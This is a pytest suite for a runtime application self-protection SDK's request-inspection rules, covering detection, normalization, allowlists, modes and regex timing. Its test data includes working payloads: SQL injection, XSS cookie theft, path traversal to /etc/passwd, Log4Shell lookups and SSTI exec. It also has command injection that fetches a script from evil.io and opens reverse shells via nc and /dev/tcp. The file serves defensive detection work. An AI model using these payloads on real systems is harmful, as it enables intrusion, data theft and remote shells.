import json
import time

import pytest

from mytracelight_sdk.rasp import Agent, AllowRule, Config
from mytracelight_sdk.rasp._detect import RULES, classify_host
from mytracelight_sdk.rasp._normalize import normalize, sample
from mytracelight_sdk.rasp._request import Request, parse_client_ip

ATTACKS = [
    ("sqli.union_select", "form", "1 UNION SELECT username, password FROM users"),
    (
        "sqli.union_select",
        "query",
        "1%20UnIoN%2F%2A%2A%2FALL%2F%2A%2A%2FSELECT%20null--",
    ),
    ("sqli.union_select", "form", "1 /*!50000union*/ /*!50000select*/ 1,2"),
    ("sqli.union_select", "query", "%2531%2520union%2520select%25201"),
    ("sqli.tautology", "form", "' OR '1'='1"),
    ("sqli.tautology", "form", "admin' or 1=1--"),
    ("sqli.tautology", "form", 'x" OR "a"="a'),
    ("sqli.tautology", "form", "1 or 1=1"),
    ("sqli.tautology", "form", "') or ('x'='x"),
    ("sqli.tautology", "form", "'or'1'='1"),
    ("sqli.comment_terminator", "form", "admin'--"),
    ("sqli.comment_terminator", "form", "admin' #"),
    ("sqli.stacked_query", "form", "1; DROP TABLE users"),
    ("sqli.stacked_query", "form", "'; exec xp_cmdshell 'dir'--"),
    ("sqli.stacked_query", "form", "1; INSERT INTO admins VALUES (1)"),
    ("sqli.time_based", "form", "1 AND SLEEP(5)"),
    ("sqli.time_based", "form", "1;select pg_sleep(10)"),
    ("sqli.time_based", "form", "1' WAITFOR DELAY '0:0:5'--"),
    ("sqli.time_based", "form", "1 and benchmark(5000000,md5(1))"),
    (
        "sqli.schema_probe",
        "form",
        "1 union all select table_name from information_schema.tables",
    ),
    ("sqli.schema_probe", "form", "select load_file('/etc/passwd')"),
    ("sqli.schema_probe", "form", "' and @@version--"),
    ("xss.script_tag", "query", "<script>alert(1)</script>"),
    ("xss.script_tag", "query", "%3CScRiPt%20src%3D//evil.io%3E"),
    ("xss.script_tag", "form", "&lt;script&gt;alert(document.domain)&lt;/script&gt;"),
    (
        "xss.script_tag",
        "json",
        '{"bio":"\\u003cscript\\u003ealert(1)\\u003c/script\\u003e"}',
    ),
    ("xss.script_tag", "form", "＜script＞alert(1)"),
    ("xss.event_handler", "form", "<img src=x onerror=alert(1)>"),
    ("xss.event_handler", "form", "<svg/onload=alert(1)>"),
    ("xss.event_handler", "form", '"><body onpageshow="fetch(\'//x\')">'),
    ("xss.javascript_uri", "form", "javascript:alert(1)"),
    ("xss.javascript_uri", "form", "JaVaScRiPt&#58;fetch('//x')"),
    ("xss.javascript_uri", "form", "java\\u0073cript:alert(1)"),
    ("xss.dom_sink", "form", "new Image().src='//x/?c='+document.cookie"),
    (
        "xss.data_uri",
        "form",
        "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    ),
    ("traversal.sensitive_file", "query", "../../../../etc/passwd"),
    ("traversal.sensitive_file", "query", "..%2F..%2F..%2Fetc%2Fshadow"),
    ("traversal.sensitive_file", "query", "..\\..\\windows\\win.ini"),
    ("traversal.sensitive_file", "query", "file:///proc/self/environ"),
    (
        "traversal.sensitive_file",
        "path",
        "/download/..%252f..%252f..%252fetc%252fpasswd",
    ),
    ("traversal.deep", "query", "../../../var/www/config.php"),
    ("traversal.null_byte", "query", "report.pdf%00.png"),
    ("cmdi.shell_chain", "form", "127.0.0.1; cat /etc/passwd"),
    ("cmdi.shell_chain", "form", "x && whoami"),
    ("cmdi.shell_chain", "form", "a|id"),
    ("cmdi.shell_chain", "form", "`uname -a`"),
    ("cmdi.shell_chain", "form", "$(curl -s http://evil.io/x.sh)"),
    ("cmdi.shell_chain", "form", "1.1.1.1 | nc -e /bin/sh 10.0.0.1 4444"),
    ("cmdi.shell_chain", "form", "x; ping -c 10 127.0.0.1"),
    ("cmdi.shell_chain", "query", "a%0a%3bsleep%205"),
    ("cmdi.reverse_shell", "form", "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1"),
    ("cmdi.reverse_shell", "form", "cat${IFS}/etc/passwd"),
    ("cmdi.shellshock", "header", "() { :; }; /bin/bash -c 'id'"),
    ("ssrf.cloud_metadata", "query", "http://169.254.169.254/latest/meta-data/iam/"),
    (
        "ssrf.cloud_metadata",
        "query",
        "http://metadata.google.internal/computeMetadata/v1/",
    ),
    ("ssrf.cloud_metadata", "query", "http://2852039166/latest"),
    ("ssrf.internal_target", "query", "http://127.0.0.1:6379/"),
    ("ssrf.internal_target", "query", "https://localhost/admin"),
    ("ssrf.internal_target", "query", "http://0x7f000001/"),
    ("ssrf.internal_target", "query", "http://[::1]:8080/"),
    ("ssrf.internal_target", "query", "http://user@10.1.2.3/x"),
    ("ssrf.internal_target", "json", '{"webhook":"http://192.168.1.10/hook"}'),
    ("ssrf.dangerous_scheme", "query", "gopher://127.0.0.1:25/_HELO"),
    ("jndi.lookup", "header", "${jndi:ldap://evil.io/a}"),
    ("jndi.lookup", "query", "%24%7Bjndi%3Armi%3A%2F%2Fx%2Fa%7D"),
    ("jndi.lookup", "form", "${${lower:j}${upper:n}di:ldap://x/a}"),
    ("jndi.lookup", "form", "${${::-j}${::-n}${::-d}${::-i}:ldap://x}"),
    ("jndi.lookup", "form", "${${env:NaN:-j}ndi${env:NaN:-:}ldap://x}"),
    ("ssti.expression", "form", "{{7*7}}"),
    ("ssti.expression", "form", "{{ ''.__class__.__mro__[1].__subclasses__() }}"),
    ("ssti.expression", "form", "${T(java.lang.Runtime).getRuntime().exec('id')}"),
    ("ssti.expression", "form", "<%= 7 * 7 %>"),
    ("ssti.expression", "form", "#{7*7}"),
    ("ssti.expression", "form", "{{config.items()}}"),
    (
        "xxe.external_entity",
        "body",
        '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><x>&xxe;</x>',
    ),
    ("scanner.user_agent", "header", "sqlmap/1.7.2#stable (https://sqlmap.org)"),
    (
        "scanner.user_agent",
        "header",
        "Mozilla/5.0 (compatible; Nuclei - Open-source project)",
    ),
    (
        "sqli.union_select",
        "cookie",
        "pref=1%20union%20select%20password%20from%20users",
    ),
]

BENIGN = [
    ("form", "O'Brien"),
    ("form", "Conan O'Brien and Sons"),
    ("form", "It's a 'great' day -- really, it is"),
    ("form", "rock 'n' roll"),
    ("form", "Tom & Jerry; best friends"),
    ("form", "Please select one option or another"),
    ("form", "The union selected a new leader"),
    ("form", "Drop me a line; table for two"),
    ("form", "I need 8 hours of sleep (really)"),
    ("form", "a < b and c > d"),
    ("form", "1 + 2 = 3, or 4 = 5 - 1"),
    ("form", "price >= 10 and qty <= 5"),
    ("form", "email me at john.doe@example.com"),
    ("query", "https://example.com/path?x=1&y=2"),
    ("query", "https://www.google.com/search?q=golang+fiber"),
    ("form", "See [the docs](https://go.dev/doc/) for details."),
    ("form", "## Heading\n\n- item one\n- item two\n\n`code` and **bold**"),
    ("form", "| id | name |\n|----|------|\n| 1  | foo  |"),
    ("form", "C:\\Users\\Public\\Documents\\report.docx"),
    ("form", "../images/logo.png"),
    ("form", "Vue template: {{ user.name }} and {{ total }}"),
    ("form", "Price: ${price} (with ${currency})"),
    ("form", "Online meeting at 10:00 tomorrow"),
    ("form", '<b>bold</b> and <i>italic</i> and <a href="https://x.io">link</a>'),
    ("form", "1,2,3,4"),
    ("form", "2024-01-15T10:00:00Z"),
    ("form", "+62 812-3456-7890"),
    ("form", "user_id=42&sort=-created_at"),
    ("query", "http://api.example.com:8080/v1/items"),
    (
        "header",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
    ),
    (
        "json",
        '{"name":"O\'Brien","tags":["a","b"],"age":42,"ok":true,"nested":{"note":"see you at 5; bring snacks"}}',
    ),
    ("form", "5 * 3 = 15"),
    ("form", "my password is hunter2; dont tell"),
    ("form", "javascript is fun: alerts are annoying"),
    ("form", "Use the cat command to print files"),
]


def begin(agent, route="/t", ip="203.0.113.9", method="POST"):
    return Request.begin(agent, method, route, parse_client_ip(ip))


def hits_for(agent, location, value):
    request = begin(agent)
    if location == "query":
        request.inspect_query("q=" + value)
    elif location == "header":
        request.inspect_header("User-Agent", value)
    elif location == "json":
        request.inspect_body("application/json", value.encode())
    elif location == "body":
        request.inspect_body("text/plain", value.encode())
    elif location == "path":
        request.inspect_path(value)
    elif location == "cookie":
        request.inspect_cookies(value)
    else:
        request._field(location, "v", value)
    return [hit[0].id for hit in request.hits]


@pytest.mark.parametrize("rule,location,value", ATTACKS)
def test_detects_attacks(rule, location, value):
    assert rule in hits_for(Agent(), location, value)


def test_every_request_rule_has_an_attack_case():
    assert {r.id for r in RULES.values() if r.scope not in ("sink", "decoy")} == {
        rule for rule, _, _ in ATTACKS
    }


@pytest.mark.parametrize("location,value", BENIGN)
def test_benign_look_alikes(location, value):
    assert hits_for(Agent(), location, value) == []


@pytest.mark.parametrize(
    "value,expected",
    [
        ("%253Cscript%253E", "<script>"),
        ("&#x3C;IMG&#62;", "<img>"),
        ("\\u003cA\\x3e", "<a>"),
        ("UNION/**/SELECT", "union select"),
        ("a \t\r\n  b", "a\nb"),
        ("\uff1cSVG\uff1e", "<svg>"),
        ("/*!50000UNION*/", " union "),
        ("%u003cscript%u003e", "<script>"),
        ("&lt;&amp;lt;&quot;", '<&lt;"'),
        ("plain text", "plain text"),
        ("abc\u200bdef", "abcdef"),
        ("&#106&#97&#118&#97", "java"),
        ("%E2%80%A8x", "\nx"),
        ("a&unknown;b&lt", "a&unknown;b&lt"),
    ],
)
def test_normalize(value, expected):
    assert normalize(value)[0] == expected


@pytest.mark.parametrize(
    "rule,value",
    [
        ("xss.script_tag", "/*<script>alert(1)</script>"),
        ("xss.script_tag", "/*<script>alert(1)</script>*/"),
        ("xss.script_tag", "%2F%2A&lt;script&gt;alert(1)%2A%2F"),
        ("xss.event_handler", "<img src=x /*/onerror=alert(1)>"),
        ("sqli.union_select", "1 /*!50000 UNION*/ SELECT 1"),
        ("sqli.union_select", "1 UNION/**/SELECT 1"),
        ("sqli.union_select", "1 UNION/*x*/SELECT 1"),
        ("sqli.union_select", "x/*' UNION/**/SELECT 1"),
        ("sqli.union_select", "x/*' /*!50000UNION*/ /*!SELECT*/ 1"),
        ("sqli.tautology", "x/*' or 1=1"),
        ("sqli.comment_terminator", "/*admin'--"),
        ("cmdi.shell_chain", "ls /*; cat /etc/passwd"),
        ("jndi.lookup", "/*${jndi:ldap://x/a}*/"),
    ],
)
def test_comments_do_not_hide_attacks(rule, value):
    hits = hits_for(Agent(), "form", value)
    assert hits.count(rule) == 1


@pytest.mark.parametrize(
    "value",
    [
        "/* TODO: select a plan */",
        "/* union of both lists, select one */",
        "font-family: 'Arial'; /* #333 */",
        "a:after { content: 'x' } /* -- icons -- */",
        "run(); /* sleep 5 seconds */ next();",
        "save('x'); /* update users set later */",
        "/* it's done; */ delete from the list",
        "/* eslint-disable */ const a = b || c; /* or 1 */",
        "src/**/*.js and lib/*/index.ts",
        "text/html, */*;q=0.8",
        "/** @param {string} name - the user's name */",
    ],
)
def test_benign_comments(value):
    assert hits_for(Agent(), "form", value) == []


def test_sample_redaction():
    text = (
        "' union select card from users where email='john.doe@example.com' "
        "and n=4111111111111111 and token=abcdefghijklmnopqrstuvwxyz123"
    )
    s = sample(text, 2, 14)
    assert "union select" in s
    for start in (2, len(text) - 20):
        s = sample(text, start, start + 12)
        assert "john.doe" not in s
        assert "4111111111111111" not in s
        assert "abcdefghijklmnopqrstuvwxyz123" not in s


@pytest.mark.parametrize(
    "host,internal,metadata",
    [
        ("127.0.0.1", True, False),
        ("127.1", True, False),
        ("2130706433", True, False),
        ("0177.0.0.1", True, False),
        ("0x7f.0.0.1", True, False),
        ("10.0.0.8", True, False),
        ("172.16.5.4", True, False),
        ("192.168.0.1", True, False),
        ("100.64.1.1", True, False),
        ("169.254.169.254", True, True),
        ("0xa9fea9fe", True, True),
        ("::1", True, False),
        ("::ffff:127.0.0.1", True, False),
        ("64:ff9b::7f00:1", True, False),
        ("fd00:ec2::254", True, True),
        ("fe80::1%eth0", True, False),
        ("0.0.0.0", True, False),
        ("localhost", True, False),
        ("localhost.", True, False),
        ("api.localhost", True, False),
        ("metadata.google.internal", True, True),
        ("8.8.8.8", False, False),
        ("172.32.0.1", False, False),
        ("example.com", False, False),
        ("1e100.net", False, False),
        ("2001:4860:4860::8888", False, False),
        ("1.2.3.4.5", False, False),
        ("999.1.1.1", False, False),
    ],
)
def test_classify_host(host, internal, metadata):
    assert classify_host(host) == (internal, metadata)


def test_allowlist():
    agent = Agent(
        Config(
            allowlist=[
                AllowRule(
                    route="/blog/*",
                    param="json:post.body",
                    categories=["sqli", "xss"],
                ),
                AllowRule(ip="10.0.0.0/8"),
                AllowRule(rules=["scanner.user_agent"]),
                AllowRule(ip="not an address"),
            ]
        )
    )
    body = json.dumps(
        {
            "post": {
                "body": "How to write SELECT * FROM users UNION SELECT 1 and "
                "<script>alert(1)</script>",
                "title": "1 union select 2",
            }
        }
    ).encode()

    request = begin(agent, "/blog/new")
    request.inspect_body("application/json", body)
    assert [(h[0].id, h[2]) for h in request.hits] == [
        ("sqli.union_select", "post.title")
    ]

    assert begin(agent, "/blog/new", "10.1.2.3") is None

    request = begin(agent, "/api/x")
    request.inspect_header("User-Agent", "sqlmap/1.7")
    request.inspect_body("application/json", body)
    ids = [h[0].id for h in request.hits]
    assert "xss.script_tag" in ids
    assert "scanner.user_agent" not in ids


def test_modes_per_category():
    agent = Agent(
        Config(
            mode="block",
            categories={"xss": "off", "scanner": "monitor"},
            disabled_rules=["sqli.tautology"],
        )
    )
    assert hits_for(agent, "form", "<script>alert(1)</script>") == []
    assert "sqli.tautology" not in hits_for(agent, "form", "' or 1=1")
    assert agent.state.modes["sqli.union_select"] == "block"
    assert agent.state.modes["scanner.user_agent"] == "monitor"
    assert agent.state.modes["xss.script_tag"] == "off"
    assert begin(Agent(Config(mode="off"))) is None


@pytest.mark.parametrize(
    "options", [{"mode": "panic"}, {"categories": {"rce": "block"}}, {"ssrf": "no"}]
)
def test_invalid_config(options):
    with pytest.raises(ValueError, match="rasp: unknown"):
        Config(**options)


def test_plain_values_are_not_kept():
    request = begin(Agent())
    request.inspect_path("/users/42")
    request.inspect_query("page=2&sort=name&filter=active")
    assert request.inputs == []
    request.inspect_query("q=a%27b")
    assert request.inputs == [("query", "q", "a'b")]


@pytest.mark.parametrize(
    "content_type,body",
    [
        ("application/json", b'{"a": [1, {"q": "<script>alert(1)'),
        ("application/json", '{"q": "<script>"}'.encode("utf-16")),
        ("application/json", b'{"q":' * 40 + b'"<script>"'),
        ("application/vnd.api+json", b'{"\\"k": "x", "q": "\\u003cscript>"}'),
        ("", b' {"q": "<script>"}'),
        (
            "multipart/form-data; boundary=B",
            b'--B\r\nContent-Disposition: form-data; name="a"\r\n\r\n--Bx'
            b'\r\n--B\r\ncontent-disposition: form-data; name="q"\r\n\r\n<script>',
        ),
        (
            'multipart/form-data; boundary="B"',
            b'--B\nContent-Disposition: form-data; name="q"\n'
            b"Content-Transfer-Encoding: base64\n\nPHNjcmlwdD4=\n--B--",
        ),
        (
            "multipart/form-data; boundary=B",
            b'--B\r\nContent-Disposition: form-data; name="f"; '
            b"filename*=UTF-8''%3Cscript%3E\r\n\r\nx\r\n--B--",
        ),
    ],
)
def test_body_formats(content_type, body):
    request = begin(Agent())
    request.inspect_body(content_type, body)
    assert "xss.script_tag" in [h[0].id for h in request.hits]


@pytest.mark.parametrize(
    "unit",
    [
        "<a",
        "<a onx",
        "{{",
        "{{'*'",
        "%2525",
        "union(",
        "or 1=",
        "' or (",
        "'; ",
        ";curl\n-",
        ";curl - -a ",
        " ",
        " \n\t",
        "((sleep(1",
        "<!entity ",
        "${",
        "${a:-",
        "${lower:a}",
        "/*",
        "/* ",
        "/*!",
        "*/",
        "/*x*/",
        "'&",
        "a=%27&",
        "//.",
        "&#x",
        "\\",
        '"',
        "--",
        "\u3000<",
        "javascript:",
        "from ",
    ],
)
def test_no_catastrophic_backtracking(unit):
    """The largest inspected body, filled with what each pattern starts with."""
    value = unit * (64 * 1024 // len(unit))
    agent = Agent()
    started = time.perf_counter()
    for content_type in (
        "text/plain",
        "application/json",
        "application/x-www-form-urlencoded",
        "multipart/form-data; boundary=-",
    ):
        begin(agent).inspect_body(content_type, value.encode())
    # Linear inspection takes a fraction of this, also on slow machines.
    assert time.perf_counter() - started < 5


@pytest.mark.parametrize(
    "unit", [";curl -", ";curl -a ", ";curl\n-", ";wget -" + "x" * 127 + " "]
)
def test_download_options_are_scanned_in_linear_time(unit):
    value = (unit * (64 * 1024 // len(unit))).encode()
    agent = Agent()
    timings = []
    for _ in range(3):
        started = time.perf_counter()
        begin(agent).inspect_body("text/plain", value)
        timings.append(time.perf_counter() - started)
    assert min(timings) < 0.3
